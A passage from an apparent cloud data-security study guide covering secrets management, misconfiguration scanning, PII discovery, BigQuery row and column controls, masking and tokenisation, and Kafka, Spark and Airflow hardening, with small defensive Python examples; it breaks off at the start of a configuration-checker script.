**Kubernetes Secrets are not encrypted by default** in the sense people assume: they are base64-encoded in etcd. Enable encryption at rest for etcd (on GKE, application-layer secrets encryption with a Cloud KMS key), restrict `get secrets` in RBAC, or use an external secrets operator that syncs from Secret Manager or Vault.

> **Interview:** "How do you keep secrets out of a CI/CD pipeline?" Prefer no secrets: use workload identity federation so the pipeline exchanges its own identity token for a short-lived cloud token. Where a secret is unavoidable, store it in the secret manager, grant the pipeline identity access to only that secret, mask it in logs, scan commits with a secret scanner, and rotate on a schedule and on any suspicion.

> **Interview:** "Secret Manager versus Vault?" Secret Manager is a managed, cloud-native store with IAM, versions and audit logs, simple to run. Vault is a self-managed platform with dynamic, leased secrets, many secret engines and multi-cloud reach, at the price of operating it. Many organisations use the cloud store for static secrets and Vault when they need dynamic credentials or one system across clouds.
:::

::: check
?? Why is deleting a leaked key from the latest commit not enough?
It remains in git history and possibly in clones, forks, CI caches and images. Treat it as compromised: revoke and rotate it, then clean up.

?? What is the difference between a static secret and a dynamic secret?
A static secret is stored and reused until someone changes it. A dynamic secret is generated on request for a client with a lease and revoked automatically when the lease ends, so a leak has a short lifetime.

?? How does Workload Identity Federation remove the need for a service account key in GitHub Actions?
The workflow presents its OIDC token from GitHub to Google's security token service, which checks the configured trust and returns a short-lived Google access token, so no long-lived key is stored in GitHub.
:::

::: resources
- Docs: [Secret Manager overview](https://cloud.google.com/secret-manager/docs/overview) · versions, IAM, rotation
- Docs: [Workload Identity Federation](https://cloud.google.com/iam/docs/workload-identity-federation) · keyless access from outside Google Cloud
- Docs: [Workload Identity Federation for GKE](https://cloud.google.com/kubernetes-engine/docs/concepts/workload-identity) · pods with their own Google identity
- Docs: [What is Vault?](https://developer.hashicorp.com/vault/docs/what-is-vault) · HashiCorp's introduction to secrets engines and leases
- Article: [OWASP Secrets Management Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Secrets_Management_Cheat_Sheet.html) · lifecycle, rotation, leak response
- Repo: [Gitleaks](https://github.com/gitleaks/gitleaks) · open-source secret scanner for repositories and history
- Video: [Goodbye Service Account Keys, Hello Workload Identity Federation](https://www.youtube.com/watch?v=XcKT_0kFqBw) · the keyless pattern in practice
:::

### Cloud misconfigurations: public buckets, open ports and over-privileged roles

::: plain
Most burglars do not pick locks; they try the doors that are already unlocked. Cloud misconfigurations are unlocked doors: a storage bucket anyone on the internet can read, a database port open to the whole world, a service account allowed to do everything. Scanning for them is like walking around your own building with a checklist before someone else does.
:::

**The big three.** Incident after incident comes down to the same few settings.

- **Public storage.** A bucket or dataset readable by `allUsers` (anyone) or `allAuthenticatedUsers` (anyone with any Google account, which is effectively anyone). Attackers and researchers enumerate bucket names; a listing can be as simple as an HTTP GET.
- **Open ports.** A firewall rule with source `0.0.0.0/0` (the whole internet) on SSH (22), RDP (3389), or databases such as PostgreSQL (5432) or MongoDB (27017). Internet-wide scanners find them in hours.
- **Over-privileged identities.** The primitive Owner and Editor roles, service accounts with broad roles, wildcard permissions, long-lived keys, and identities that can impersonate stronger ones.

Related classics: default service accounts with Editor rights, unencrypted snapshots shared publicly, missing audit logs, and public IP addresses on machines that only need internal access.

**A checker you can run on your own exports.** The script below reads a JSON file with three parts (IAM bindings, firewall rules and buckets). Real data comes from `gcloud projects get-iam-policy`, `gcloud compute firewall-rules list --format=json` and `gcloud storage buckets describe`, all **not run** in this guide. The file used here was generated for the exercise with invented names, covering every bad pattern once, so the output shows what a scanner reports. It is a teaching model of what Security Command Center and open-source scanners do at scale.

```python
import json, sys
cfg = json.load(open(sys.argv[1]))
findings = []
BROAD = {"roles/owner", "roles/editor"}
for b in cfg["iam"]["bindings"]:
    for m in b["members"]:
        if m in ("allUsers", "allAuthenticatedUsers"):
            findings.append(("CRITICAL", f"{b['role']} granted to {m}"))
        elif b["role"] in BROAD:
            findings.append(("HIGH", f"primitive role {b['role']} for {m}"))
        elif m.endswith("@gmail.com"):
            findings.append(("MEDIUM", f"consumer account {m} has {b['role']}"))
def ports(rule):
    for a in rule.get("allowed", []):
        if a["IPProtocol"] == "all": yield "all"
        for p in a.get("ports", ["all"]): yield p
def covers(p, n):
    if p == "all": return True
    lo, _, hi = p.partition("-")
    return int(lo) <= n <= int(hi or lo)
for r in cfg["firewalls"]:
    if r["direction"] == "INGRESS" and "0.0.0.0/0" in r["sourceRanges"]:
        ps = list(ports(r))
        for n, name in ((22, "SSH"), (3389, "RDP"), (5432, "PostgreSQL")):
            if any(covers(p, n) for p in ps):
                findings.append(("HIGH", f"firewall {r['name']}: {name} ({n}) open to the internet"))
        if "all" in ps: findings.append(("CRITICAL", f"firewall {r['name']}: all ports open to the internet"))
for b in cfg["buckets"]:
    if any(m in ("allUsers", "allAuthenticatedUsers") for x in b["iam"] for m in x["members"]):
        findings.append(("CRITICAL", f"bucket {b['name']} is public"))
    if b["publicAccessPrevention"] != "enforced":
        findings.append(("LOW", f"bucket {b['name']}: public access prevention not enforced"))
    if not b["uniformBucketLevelAccess"]:
        findings.append(("LOW", f"bucket {b['name']}: uniform bucket-level access is off"))
order = {"CRITICAL": 0, "HIGH": 1, "MEDIUM": 2, "LOW": 3}
for sev, msg in sorted(findings, key=lambda f: order[f[0]]): print(f"{sev:8} {msg}")
print(f"{len(findings)} findings")
sys.exit(1 if findings else 0)
```

```text
CRITICAL roles/storage.objectViewer granted to allUsers
CRITICAL roles/iam.serviceAccountTokenCreator granted to allAuthenticatedUsers
CRITICAL bucket demo-raw-zone is public
HIGH     primitive role roles/owner for user:dev@example.com
HIGH     primitive role roles/editor for serviceAccount:etl@demo-proj.iam.gserviceaccount.com
HIGH     firewall allow-ssh: SSH (22) open to the internet
HIGH     firewall allow-db: RDP (3389) open to the internet
HIGH     firewall allow-db: PostgreSQL (5432) open to the internet
MEDIUM   consumer account user:contractor@gmail.com has roles/bigquery.dataViewer
LOW      bucket demo-raw-zone: public access prevention not enforced
LOW      bucket demo-raw-zone: uniform bucket-level access is off
11 findings
```

The exit code was 1 when findings existed, which lets a CI job fail the build. One result looks odd on purpose: the rule named `allow-db` allowed ports `5432` and `3000-4000`, and the range covers 3389, so the checker also flagged RDP. **Port ranges hide exposure**, which is why checkers must expand them. The rule `allow-web` (443 open to the world) was correctly **not** flagged: a public HTTPS port on a web front end is normal, although it should sit behind a load balancer. Nothing is flagged for the `allow-all-internal` rule because its source is a private range, yet `all` protocols between everything internal is still worth reviewing.

**Managed and open-source scanners.**

| Tool | What it does | Notes |
|---|---|---|
| Security Command Center (SCC) | Google's built-in posture and threat service; Security Health Analytics detects misconfigurations such as public buckets, open SSH and RDP, and keys not rotated | Tiers differ; the premium tiers add threat detection and compliance reports |
| Prowler | Open-source scanner for AWS, Azure, GCP and Kubernetes against CIS and other benchmarks | Run with read-only credentials |
| ScoutSuite | Open-source multi-cloud auditing | Produces an HTML report |
| Checkov, Trivy | Scan Terraform and Kubernetes files **before** deployment (infrastructure as code scanning) | Catch problems in pull requests |
| Cloud Custodian | Policy-as-code rules that can also remediate | Useful for automatic fixes |

Scanning **your own** accounts with read-only roles is normal practice. Scanning someone else's cloud resources without permission is not, and bucket-name guessing against other people's data can break computer misuse laws.

**Fixing, not just finding.** Shift left: prevent with organisation policy (public access prevention, no external IPs, no service account keys), review Terraform in pull requests with a scanner, then detect drift in the live account with SCC or an open-source scanner, and route findings to owners with a deadline. A finding list nobody owns is shelfware.

> **Pitfall:** "Uniform bucket-level access" makes a Cloud Storage bucket use IAM only, instead of mixing IAM with legacy per-object ACLs. Buckets still using ACLs hide public objects from people reading only bucket-level IAM.

> **Tip:** Start with a baseline, not perfection. Fix every critical and high finding first, suppress the accepted risks with an expiry date and an owner, and then tighten each week.

::: deeper
**Reading a finding like an attacker.** A public bucket is not only a privacy issue. Data lakes often contain keys, notebooks, exports and config files. Those let an attacker pivot into other systems, which is the chain pattern from the first topic. When you triage, ask what else the exposed data unlocks.

**IAM over-privilege in practice.** Google's IAM Recommender analyses granted permissions against the permissions actually used (over about 90 days) and suggests removing unused roles; policy intelligence tools show which principals can access a resource. Use them to shrink roles gradually, because cutting a role abruptly can break production jobs. Also watch impersonation chains: a principal with `iam.serviceAccounts.getAccessToken` on a strong service account has that account's rights.

**Infrastructure as code example (not run).** The Terraform below creates a bucket that resists the two misconfigurations above. It is shown as text, has not been applied, and the resource arguments should be checked against the provider documentation for your version.

```text
resource "google_storage_bucket" "curated" {
  name                        = "example-curated-zone"
  location                    = "EU"
  uniform_bucket_level_access = true
  public_access_prevention    = "enforced"
  versioning { enabled = true }
}
```

**Sandbox: tightening a container in the same spirit.** The same idea (remove what you do not need) applies to workloads. Two short-lived containers from the local `kindest/node` image ran the same probe, one with defaults and one hardened with `--user 65534:65534 --cap-drop ALL --read-only --security-opt no-new-privileges --network none`. Hardening produced this difference:

```text
default : uid 0, CapEff 00000000a80425fb, write to / succeeded, NoNewPrivs 0
hardened: uid 65534, CapEff 0000000000000000, "Read-only file system", NoNewPrivs 1,
          no route to the metadata address (curl exit 7)
```

Both containers used `--rm` and were removed at once. The hardened run had no capabilities, a read-only root and no network, so a flaw in the application gives an attacker far less to work with, and it cannot reach a metadata endpoint at all.

**Version note.** SCC tier names, finding categories and service names change, and Google has renamed several data governance products in recent years. Rely on the documentation for the current names.

> **Interview:** "How would you find and prevent public buckets across hundreds of projects?" Prevent with the organisation policy constraint for public access prevention at the organisation or folder. Detect with Security Command Center or an open-source scanner across the organisation using read-only roles, and alert on new public IAM bindings through audit log sinks. Use IaC scanning in pull requests so misconfigured buckets never deploy.

> **Interview:** "A scanner reports SSH open to 0.0.0.0/0 on a production VM. What do you do?" Check whether it is really reachable and what runs on it. Remove the rule, and replace it with Identity-Aware Proxy for TCP forwarding or OS Login over a bastion or private path, restrict source ranges if a rule must stay, review the VM's logs and service account for misuse, and add an organisation policy or IaC check so the rule cannot be reintroduced.
:::

::: check
?? What is the difference between `allUsers` and `allAuthenticatedUsers` in a Google Cloud IAM binding?
`allUsers` means anyone on the internet, with or without signing in. `allAuthenticatedUsers` means anyone signed in with any Google account, which is still effectively the public.

?? Why must a firewall checker expand port ranges?
A range such as `3000-4000` includes 3389 (RDP). Matching only the literal list of ports would miss the exposure.

?? Name two ways to stop misconfigurations before they reach production.
Organisation policy constraints (for example public access prevention) and scanning Terraform or Kubernetes files in pull requests. Policy-as-code admission checks are another.
:::

::: resources
- Docs: [Security Command Center overview](https://cloud.google.com/security-command-center/docs/concepts-security-command-center-overview) · tiers, findings and sources
- Docs: [Security Health Analytics findings](https://cloud.google.com/security-command-center/docs/concepts-vulnerabilities-findings) · the misconfiguration categories it detects
- Docs: [IAM recommender](https://cloud.google.com/policy-intelligence/docs/role-recommendations-overview) · right-sizing roles from real usage
- Repo: [Prowler](https://github.com/prowler-cloud/prowler) · open-source cloud security scanner
- Repo: [Checkov](https://github.com/bridgecrewio/checkov) · scans Terraform and Kubernetes manifests before deployment
- Video: [How to detect threats in your Google Cloud environment with Security Command Center](https://www.youtube.com/watch?v=O88VMQWcuQQ) · a Google walkthrough
- Article: [CISA cloud security technical reference architecture](https://www.cisa.gov/resources-tools/resources/cloud-security-technical-reference-architecture) · a government view of cloud security layers
:::

## Protecting data

The first group secured the platform. This group follows the data itself: first finding out what you hold and how long you keep it, then limiting who sees which rows and columns in the warehouse, then the security settings of the pipeline tools that move it, then the laws that say what you must do with personal data, and finally how to notice when data leaves. The last topic extends all of this to AI systems, which read your data and act on it.

[[fig:cloudsec_bq]]

### Data classification, retention and discovery

::: plain
You cannot lock up what you do not know you own. Imagine a warehouse where nobody has counted the boxes: some hold spare cables, some hold cash, and the labels are missing. Classification is putting a label on each box (public, internal, confidential, restricted) so that the strong locks go on the boxes that need them. Retention is the rule that says how long each box may stay before it must be shredded. Discovery is walking the aisles to find boxes nobody remembered.
:::

**Why start here.** Most data engineering teams protect "the data" as one lump. In reality a lake holds a mix: public reference tables, internal metrics, customer emails, payment data, health records. If every table gets the same protection, the sensitive ones are under-protected or the whole platform is too locked down to use. If the sensitive ones are unknown, they end up in a test bucket or a forgotten export. A breach of data you did not know you had is the worst kind.

**Classification levels.** Organisations usually define three to five levels. A common scheme:

| Level | Meaning | Examples | Typical controls |
|---|---|---|---|
| Public | Safe to publish | Marketing pages, open datasets | Integrity checks |
| Internal | For staff only | Org charts, product metrics | Authenticated access, standard encryption |
| Confidential | Harmful if leaked | Customer lists, contracts | Least privilege, CMEK, audit logs, masking |
| Restricted | Legal or severe harm | Card numbers, health data, credentials | Tokenisation, tight perimeter, strict retention, access reviews |

Write the levels down, state who decides the level of a dataset (the **data owner**, a business person, not the engineer), and connect each level to concrete controls. A table of levels with no controls is just paper.

**Kinds of sensitive data.** **PII** (personally identifiable information) identifies a person on its own or combined: name, email, phone, national ID, IP address, device id, precise location. **Sensitive categories** under privacy law include health, biometrics, religion and ethnicity. **Financial data** includes card numbers (PCI DSS scope) and bank accounts. **Secrets** (keys and passwords) are data too and often hide in raw logs.

**Discovery.** A data lake accumulates columns and files with no owner. Discovery tools scan content and metadata to find sensitive data. On Google Cloud, **Sensitive Data Protection** (the service formerly called Cloud DLP) inspects Cloud Storage, BigQuery and Datastore for more than a hundred built-in **infoTypes** (email address, credit card number, national identifiers by country) plus custom ones you define with patterns or dictionaries, and can run scheduled scans that write findings to BigQuery or raise alerts. Its profiling feature builds a sensitivity and data-risk profile per table and column across an organisation. **Dataplex** provides the catalog and governance layer (the former Data Catalog capabilities), where tags and **policy tags** describe columns and feed access control, as the next topic shows.

**How detection works, in miniature.** Detectors combine patterns with **validation** to cut false alarms. A 16-digit number is not necessarily a card: card numbers carry a check digit computed with the **Luhn algorithm**. The script below, run locally on three invented lines (the card number is a widely published test number), shows pattern plus validation. It is a teaching model of what infoType detectors do.

```python
import re
def luhn(n):
    s = 0
    for i, ch in enumerate(reversed(n)):
        d = int(ch)
        if i % 2 == 1:
            d *= 2
            if d > 9: d -= 9
        s += d
    return s % 10 == 0
PATTERNS = {"email": re.compile(r"\b[\w.+-]+@[\w-]+\.[\w.]+\b"),
            "card candidate": re.compile(r"\b(?:\d[ -]?){13,19}\b"),
            "india PAN": re.compile(r"\b[A-Z]{5}\d{4}[A-Z]\b")}
rows = ["order 4111 1111 1111 1111 paid by asha@example.com",
        "ref 1234 5678 9012 3456 internal ticket",
        "PAN ABCDE1234F on file"]
for row in rows:
    for name, rx in PATTERNS.items():
        for m in rx.finditer(row):
            val = m.group().strip()
            if name == "card candidate":
                ok = luhn(re.sub(r"\D", "", val))
                print(f"{name}: {val!r} -> {'Luhn valid, likely a card' if ok else 'Luhn invalid, ignore'}")
            else:
                print(f"{name}: {val!r}")
```

```text
email: 'asha@example.com'
card candidate: '4111 1111 1111 1111' -> Luhn valid, likely a card
card candidate: '1234 5678 9012 3456' -> Luhn invalid, ignore
india PAN: 'ABCDE1234F'
```

The second 16-digit number was correctly ignored, so the team is not flooded with false positives. Real detectors also use context words nearby ("card", "CVV") and likelihood scores.

**Retention.** Keeping data forever is a liability: it enlarges the blast radius of a breach, it costs money, and privacy laws (the GDPR's **storage limitation** principle) require personal data to be kept no longer than needed. Define a retention period per class and per purpose, and then **enforce it in the platform**, not in a wiki: Cloud Storage **lifecycle rules** delete or archive objects by age, BigQuery supports **table and partition expiration**, and Pub/Sub and logging have their own retention settings. Exceptions exist: legal hold, audit trails and financial records have minimum periods, so retention is a policy decision with legal input.

```sql
-- NOT RUN (BigQuery, needs a project): partition expiry after 400 days
ALTER TABLE analytics.events
SET OPTIONS (partition_expiration_days = 400);
```

> **Pitfall:** Copies defeat retention. A table may expire on schedule while the same data lives in exports, notebooks, backups, a test dataset and a BI extract. Lineage (knowing where data flows) is what makes deletion complete.

> **Tip:** Tag at the point of ingestion. Adding a sensitivity label when a dataset is registered costs minutes; finding and labelling it two years later costs weeks.

::: deeper
**Inspection versus profiling versus classification by source.** Three approaches complement each other. **Content inspection** looks at actual values (accurate, costly on large tables, so sample). **Metadata heuristics** use column names (`ssn`, `dob`) and types (cheap but misses disguised columns). **Lineage-based** labelling propagates labels from a source column to everything derived from it. Use all three: inspect samples, use names as hints, and propagate labels downstream automatically so a derived table of a sensitive column inherits the restriction.

**False positives and negatives.** No detector is perfect. A 9-digit order number can look like a US social security number; a hashed email looks like random noise and is missed. Tune with **hotword rules** (raise the likelihood when a nearby word matches), exclusion dictionaries, and human review of the top findings. Keep the scan cost in mind: scanning petabytes row by row is expensive, so sample and target the highest-risk sources first.

**Discovery of unstructured and shadow data.** Logs, free-text columns, CSV exports, Jupyter notebooks and ticket attachments commonly hold PII nobody planned for. Free-text fields ("notes") in CRM exports are a classic. Scan them and avoid dumping raw payloads into logs; use structured logging with fields you control.

**Data minimisation** is the best control: do not collect, or drop at ingestion, what you do not need (for example the last octet of an IP address when analytics needs only a region). Data that does not exist cannot leak.

> **Interview:** "How would you find sensitive data in a 500-table lake?" Start from a data inventory and the catalog, then run automated discovery (Sensitive Data Protection profiles or scans) on samples to find PII columns, review the top findings with data owners, apply labels or policy tags, and feed them into access controls and retention rules. Add ingestion-time tagging and lineage so new tables are classified from day one, and repeat on a schedule.

> **Interview:** "Why is retention a security issue and not only a compliance one?" Data you no longer hold cannot be stolen. Shorter retention shrinks the impact of a breach, cuts storage and backup cost, and is required by privacy law for personal data. The control only works if it is enforced automatically, including in copies and backups.
:::

::: check
?? Why does a PII detector use validation such as the Luhn check and not only a regular expression?
A pattern alone matches many 16-digit numbers that are not cards. The Luhn checksum rejects random numbers, which lowers false positives and saves review time.

?? Who should decide the classification level of a dataset, and why?
The data owner, usually a business role, because the harm from exposure is a business and legal judgement. Engineers then implement the matching controls.

?? Name two platform features that enforce retention automatically.
Cloud Storage lifecycle rules and BigQuery table or partition expiration. Log bucket retention settings are another.
:::

::: resources
- Docs: [Sensitive Data Protection overview](https://cloud.google.com/sensitive-data-protection/docs/sensitive-data-protection-overview) · inspection, profiling and de-identification
- Docs: [Dataplex universal catalog introduction](https://cloud.google.com/dataplex/docs/introduction) · catalog, governance and data quality
- Docs: [Cloud Storage object lifecycle management](https://cloud.google.com/storage/docs/lifecycle) · automatic deletion and class changes
- Article: [ICO guidance on storage limitation](https://ico.org.uk/for-organisations/uk-gdpr-guidance-and-resources/data-protection-principles/a-guide-to-the-data-protection-principles/storage-limitation/) · what "no longer than necessary" means in practice
- Video: [How to classify and redact sensitive data](https://www.youtube.com/watch?v=LxDHd0MsFXI) · Google Cloud demonstration
- Video: [Sensitive Data Protection Demo: Configuration and Testing](https://www.youtube.com/watch?v=m-1dprv9gho) · scan configuration walkthrough
:::

### Protecting data in warehouses and lakes: row and column security, masking and tokenisation

::: plain
A bank teller can see your balance but not the bank's strategy papers, and the fraud team sees the whole account number while the help-desk sees only the last four digits. Warehouse security works the same way: different people looking at the same table see different rows and different versions of each column, depending on their job. The data stays in one place; the view changes per person.
:::

**The problem.** A warehouse serves analysts, data scientists, dashboards and partners from the same tables. Creating a separate copy of the table per audience doubles storage, drifts out of date and multiplies the places where sensitive data lives. Better to keep one copy and apply **fine-grained access control** when it is queried. BigQuery offers these layers, and the ideas carry over to Snowflake, Databricks and others.

| Control | Limits | Granularity |
|---|---|---|
| IAM on dataset or table | Who can query at all | Table or dataset |
| **Row-level access policy** | Which rows a user sees | Rows, by a filter |
| **Column-level security (policy tags)** | Who may read a column | Columns, by tag |
| **Dynamic data masking** | What a user sees in a column (hash, null, partial) | Columns, by tag and rule |
| **Authorised view** | A saved query that exposes a safe subset | View |

**Row-level security.** A row access policy defines a filter and the principals it applies to. Users who match see only rows where the filter is true; with no matching policy they see no rows at all.

```sql
-- NOT RUN (BigQuery, needs a project)
CREATE ROW ACCESS POLICY india_only
ON sales.orders
GRANT TO ("group:india-analysts@example.com")
FILTER USING (country = "IN");
```

**Column-level security with policy tags.** You create a **taxonomy** (a tree of tags such as `PII > Email`, `PII > CardNumber`) in Dataplex or Data Catalog, attach a **policy tag** to a column, and then control the role **Fine-Grained Reader** on that tag. A user without the role gets an access error if a query touches the column. Because tags are centrally managed, one IAM change on the tag affects every column that carries it, across tables and projects. You must enforce access control on the taxonomy for the tags to do anything.

**Dynamic data masking.** Instead of an error, the user can be given a **masked** value. You attach a **data policy** with a masking rule to a policy tag and list who sees what. Rules documented for BigQuery include SHA-256 hash, nullify, default value (a fixed value by type), email mask, first four characters and last four characters. Users who hold the Fine-Grained Reader role see the real value; users with only the **Masked Reader** role see the masked version; others get an error. The query is the same `SELECT`; the result differs by person.

**Authorised views.** A view runs with the permissions of its owner. If the view's dataset is **authorised** to read the source dataset, people can query the view without any access to the base table. The view chooses the columns and rows and can apply masking expressions, which makes it a flexible and portable control.

**A runnable model.** SQLite has no policy tags, but the same **view-over-a-closed-table** idea can be shown. The script below (run locally with Python's `sqlite3`; the customers are invented and the card numbers are public test numbers) builds a table and an analyst view that masks emails and cards, then a second view that filters rows.

```python
import sqlite3
db = sqlite3.connect(":memory:")
db.executescript("""
CREATE TABLE customers(id INT, name TEXT, email TEXT, country TEXT, card TEXT, spend REAL);
INSERT INTO customers VALUES
 (1,'Asha Rao','asha@example.com','IN','4111111111111111',120.5),
 (2,'Ben Hall','ben@example.org','GB','4242424242424242',80.0),
 (3,'Chen Li','chen@example.net','IN','5555555555554444',45.25);
CREATE VIEW customers_analyst AS
 SELECT id, substr(email,1,1)||'***@'||substr(email,instr(email,'@')+1) AS email_masked,
        country, '************'||substr(card,-4) AS card_masked, spend
 FROM customers;
""")
for r in db.execute("SELECT * FROM customers_analyst"): print(" ", r)
db.execute("CREATE VIEW customers_in AS SELECT * FROM customers_analyst WHERE country='IN'")
print("India team rows:", db.execute("SELECT count(*) FROM customers_in").fetchone()[0])
```

```text
  (1, 'a***@example.com', 'IN', '************1111', 120.5)
  (2, 'b***@example.org', 'GB', '************4242', 80.0)
  (3, 'c***@example.net', 'IN', '************4444', 45.25)
India team rows: 2
```

In a real warehouse the analyst is granted the view and nothing on `customers`. SQLite itself has no permissions, so this shows the shape of the idea and not the enforcement.

**Masking, pseudonymisation and tokenisation.** These words are confused often.

| Technique | What it does | Reversible? | Use |
|---|---|---|---|
| Masking | Hides part of the value (`****1111`) | No | Display, help-desk |
| Hashing | One-way digest of the value | No, but guessable for small spaces | Joining across tables without showing raw values |
| Keyed hash (HMAC) or pseudonymisation | Stable alias per value using a secret key | Only by whoever holds the key or a lookup | Analytics on users without identities |
| **Tokenisation** | Replaces the value with a random token, real value kept in a protected vault | Yes, by the vault | PCI data, card numbers |
| Format-preserving encryption | Encrypts into the same format (16 digits stay 16 digits) | Yes, with the key | Legacy systems expecting formats |

Sensitive Data Protection offers deterministic encryption, format-preserving encryption and cryptographic hashing for de-identification, with keys wrapped in Cloud KMS.

> **Pitfall:** A plain hash is not anonymisation. Hashing a six-digit PIN or a phone number lets an attacker try every possible value. In the local run of this guide a plain SHA-256 of a six-digit number was reversed by trying all 1,000,000 candidates, which took about a fifth of a second. Use a keyed hash (HMAC) with a secret, or tokenise.

> **Tip:** Grant people a view or a masked role by default, and give raw access through a separate, audited, time-limited path (a "break-glass" group with approvals). Most analytical work needs the pattern, not the person.

::: deeper
**Pseudonymisation versus anonymisation.** Under the GDPR, pseudonymised data (identifiers replaced by aliases, with the key kept separate) is still personal data, because the key exists. **Anonymised** data, where no one can reasonably re-identify a person, falls outside the law. Truly anonymising records is hard: combinations such as postcode, birth date and gender identify many people. **k-anonymity** asks that each combination of such quasi-identifiers appears at least k times. **Differential privacy** adds calibrated noise to aggregate results. Treat "we removed the names" with suspicion.

**The keyed hash in code.** A local check (run) used HMAC-SHA-256 with a random key as the pseudonym and a dictionary as the vault:

```python
import hmac, hashlib, os
key = os.urandom(32)
def pseudo(v): return "p_" + hmac.new(key, v.lower().encode(), hashlib.sha256).hexdigest()[:12]
vault = {}
def tokenise(v):
    t = "tok_" + os.urandom(6).hex(); vault[t] = v; return t
print("pseudonym is stable :", pseudo("asha@example.com") == pseudo("ASHA@example.com"))
print("token is not stable :", tokenise("4111111111111111") != tokenise("4111111111111111"))
```

Two spellings of the same email give the same alias once lower-cased, and tokenising the same card twice gives different tokens:

```text
pseudonym is stable : True
token is not stable : True
```

The first property lets analysts join and count distinct users. The second means tokens reveal nothing, but you need the vault (or deterministic tokenisation, which trades some privacy for joinability).

**How policy tags interact with queries.** A `SELECT *` that touches a restricted column fails for a user without access, which surprises teams. Use `SELECT * EXCEPT(col)` for them, or masking so the query succeeds. Tags also apply to columns copied with `CREATE TABLE AS SELECT` only while the tag is retained, so check propagation in your pipelines. Policy-tagged columns are excluded from some features, so test BI tools before rollout.

**Row policies and performance.** Row access policies add a filter to every query; with partitioned and clustered tables the filter can still prune efficiently, but complex policies with subqueries cost more. Keep them simple and group-based.

**Lakes.** Object-store lakes need the same ideas with different tools: separate buckets or prefixes per classification, IAM conditions on prefixes, column-level encryption in Parquet files (Parquet modular encryption), and catalog-level governance in Dataplex, BigLake tables and Spark engines that honour the catalog's policies. Otherwise a user who can read the bucket bypasses the warehouse rules entirely.

> **Interview:** "Authorised view versus row access policy?" An authorised view is a saved query that the view's owner is allowed to run against a source dataset; consumers get access to the view only. A row access policy attaches the filter to the table itself, for specific principals, so it applies however the table is queried. Views are flexible and can shape columns too; policies are harder to bypass because they live with the table.

> **Interview:** "Tokenisation versus encryption?" Encryption transforms data with a key and can be reversed by anyone with the key, so the data and the key must be protected. Tokenisation replaces the value with a random token and stores the mapping in a vault, so the token has no mathematical relation to the original. Tokenisation shrinks compliance scope (for example card data under PCI DSS) because systems holding only tokens hold no card data.
:::

::: check
?? What is the difference between column-level security and dynamic data masking in BigQuery?
Column-level security blocks a user without the right role from reading the column, and the query errors. Masking lets the query succeed but returns a transformed value, such as a hash or last four characters, for users with only the masked-reader role.

?? Why is a plain SHA-256 of a phone number a weak way to protect it?
The space of phone numbers is small, so an attacker can hash every candidate and compare. A keyed hash or tokenisation prevents that.

?? How can a user query a view without having any permission on the underlying table?
The view's dataset is authorised on the source dataset. The view runs with that authorisation, so the user needs access only to the view.
:::

::: resources
- Docs: [Introduction to column-level access control](https://cloud.google.com/bigquery/docs/column-level-security-intro) · policy tags and Fine-Grained Reader
- Docs: [Introduction to row-level security](https://cloud.google.com/bigquery/docs/row-level-security-intro) · row access policies
- Docs: [Introduction to data masking](https://cloud.google.com/bigquery/docs/column-data-masking-intro) · masking rules and Masked Reader
- Docs: [Authorized views](https://cloud.google.com/bigquery/docs/authorized-views) · sharing a view without sharing the table
- Article: [ICO guidance on anonymisation](https://ico.org.uk/for-organisations/uk-gdpr-guidance-and-resources/data-sharing/anonymisation/) · pseudonymisation versus anonymisation in law
- Video: [BigQuery Column-Level Security: Hide Sensitive Data with Policy Tags](https://www.youtube.com/watch?v=Th2Md4mb-qU) · step-by-step demo
- Video: [BigQuery Row-Level Security Explained](https://www.youtube.com/watch?v=og82TAbjOzk) · a worked example
:::

### Securing pipelines: Kafka, Spark and Airflow security settings

::: plain
A pipeline is a set of pipes between rooms. Security on the rooms (the warehouse, the lake) is useless if the pipes leak, if anyone can plug a new hose into the main, or if the keys to every room hang on a hook in the pump house. Securing pipelines means four things for each tool: confirm who is connecting (authentication), decide what they may do (authorisation), seal the pipe (encryption) and keep the keys out of sight (secrets).
:::

**The four questions for every tool.** For Kafka, Spark and Airflow alike, ask: how do clients **authenticate**, what **authorises** them, is traffic **encrypted**, and where do **connection secrets** live? The defaults of many open-source tools answer "nobody, nothing, no, in a file", because they were designed for a trusted network. In the cloud that assumption fails.

**Kafka.**

- **Encryption in transit:** define listeners with `SSL` or `SASL_SSL` and avoid `PLAINTEXT` outside a closed test setup. Brokers need keystores and truststores; clients verify the broker certificate. Inter-broker traffic needs protection as well.
- **Authentication:** SSL client certificates (mutual TLS), or **SASL** with a mechanism: `PLAIN` (username and password, only safe over TLS), `SCRAM-SHA-256/512` (salted challenge-response), `GSSAPI` (Kerberos) or `OAUTHBEARER` (tokens from an identity provider). Managed services use their own IAM integration.
- **Authorisation:** an **authorizer** enforces **ACLs** (access control lists) such as "principal `User:etl` may Read topic `orders`". Configure the standard authorizer and set `allow.everyone.if.no.acl.found=false`, otherwise a topic with no ACL is open to everyone.
- **Other:** protect ZooKeeper or the KRaft controllers, disable auto-creation of topics if not needed, and restrict who can run admin tools.

**Spark.**

- **Authentication between components:** `spark.authenticate=true` with a shared secret (on YARN it is generated; on Kubernetes and standalone you must supply one).
- **Encryption:** `spark.network.crypto.enabled=true` encrypts RPC traffic; `spark.io.encryption.enabled=true` encrypts shuffle and spill files written to local disk; SSL settings (`spark.ssl.*`) protect the web UI and other endpoints.
- **UI access:** the Spark UI can expose data and configuration; protect it with `spark.ui.filters` (a servlet filter for authentication) and ACLs (`spark.acls.enable`), and keep it off public networks.
- **Secrets:** pass credentials through the environment of a secrets mechanism, and do not put them in `spark-submit` arguments, which appear in process lists and UI. Spark redacts settings matching `spark.redaction.regex`, a useful safety net.

**Airflow.**

- **Authentication and RBAC:** use a real authentication backend (OAuth, LDAP, or your cloud's SSO) with role-based access control, not the default local user. Separate roles for viewers, operators and admins, and use DAG-level permissions for teams.
- **Fernet key:** Airflow encrypts connection passwords and variables in its metadata database with a Fernet key (`[core] fernet_key`). If the key is empty, secrets are stored without that protection.
- **Secrets backend:** configure `[secrets] backend` so connections and variables are read from Secret Manager or Vault, not stored in the database or in `airflow.cfg`.
- **Information leaks:** keep `expose_config` off, use a unique web secret key, run workers with their own least-privilege service accounts (one per team or DAG set), and remember that a DAG author can run arbitrary code, so DAG write access is effectively worker access.

(Airflow 3 reworked parts of the web and API layers, so option names and sections differ by version: use the documentation for the version you run.)

**A configuration checker.** Reviewers can be replaced by a script that reads the files. The script below was run locally on three small configuration files written for the exercise, deliberately full of weak settings (the keystore password is the famous default `changeit`; nothing here belongs to a real system).

```python
import configparser, sys, pathlib
